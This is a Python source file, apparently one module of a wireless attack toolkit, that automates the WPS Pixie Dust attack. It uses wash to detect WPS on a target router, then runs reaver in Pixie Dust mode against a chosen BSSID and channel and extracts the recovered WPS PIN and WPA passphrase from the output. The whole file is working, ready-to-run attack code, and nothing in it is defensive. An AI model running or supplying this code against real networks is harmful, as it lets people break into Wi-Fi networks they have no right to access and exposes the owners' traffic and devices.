"""WPS Pixie Dust attack implementation."""

import subprocess
import os
import re
from rich.console import Console

console = Console()

class WPSPixieDust:
    def __init__(self, interface):
        self.interface = interface
    
    def execute(self, target):
        """Execute WPS Pixie Dust attack."""
        console.print("[bold cyan]Executing WPS Pixie Dust Attack...[/bold cyan]")
        
        bssid = target['bssid']
        channel = target['channel']
        
        # Check if WPS is enabled
        console.print("[yellow]Checking if WPS is enabled...[/yellow]")
        if not self._check_wps_enabled(bssid, channel):
            console.print("[red]WPS not detected or disabled[/red]")
            return None
        
        console.print("[green]✓ WPS detected[/green]")
        
        # Execute Pixie Dust attack
        console.print("[yellow]Attempting Pixie Dust attack (this may take 1-2 minutes)...[/yellow]")
        password = self._pixie_dust_attack(bssid, channel)
        
        if password:
            console.print(f"[green]✓ WPS PIN cracked: {password['pin']}[/green]")
            console.print(f"[green]✓ WPA Password: {password['psk']}[/green]")
            return password['psk']
        else:
            console.print("[red]Pixie Dust attack failed[/red]")
            console.print("[yellow]Router may not be vulnerable to Pixie Dust[/yellow]")
            return None
    
    def _check_wps_enabled(self, bssid, channel):
        """Check if WPS is enabled on the target."""
        try:
            # Use wash to detect WPS
            cmd = [
                'timeout', '15',
                'wash',
                '-i', self.interface,
                '-C'  # Check WPS
            ]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            # Check if target BSSID appears in output
            if bssid.upper() in result.stdout.upper():
                return True
            
            return False
            
        except Exception as e:
            console.print(f"[red]Error checking WPS: {e}[/red]")
            return False
    
    def _pixie_dust_attack(self, bssid, channel):
        """Execute Pixie Dust attack using Reaver."""
        try:
            cmd = [
                'timeout', '120',  # 2 minute timeout
                'reaver',
                '-i', self.interface,
                '-b', bssid,
                '-c', str(channel),
                '-vv',
                '-K', '1',  # Pixie Dust mode
                '-N'        # No NACK messages
            ]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            output = result.stdout + result.stderr
            
            # Extract WPS PIN
            pin_match = re.search(r'WPS PIN: ["\']?(\d{8})["\']?', output, re.IGNORECASE)
            
            # Extract WPA PSK
            psk_match = re.search(r'WPA PSK: ["\']?([^\'"]+)["\']?', output, re.IGNORECASE)
            
            if pin_match and psk_match:
                return {
                    'pin': pin_match.group(1),
                    'psk': psk_match.group(1)
                }
            
            return None
            
        except Exception as e:
            console.print(f"[red]Error during Pixie Dust attack: {e}[/red]")
            return None
    
    def cleanup(self):
        """Cleanup (no files to clean for WPS)."""
        pass
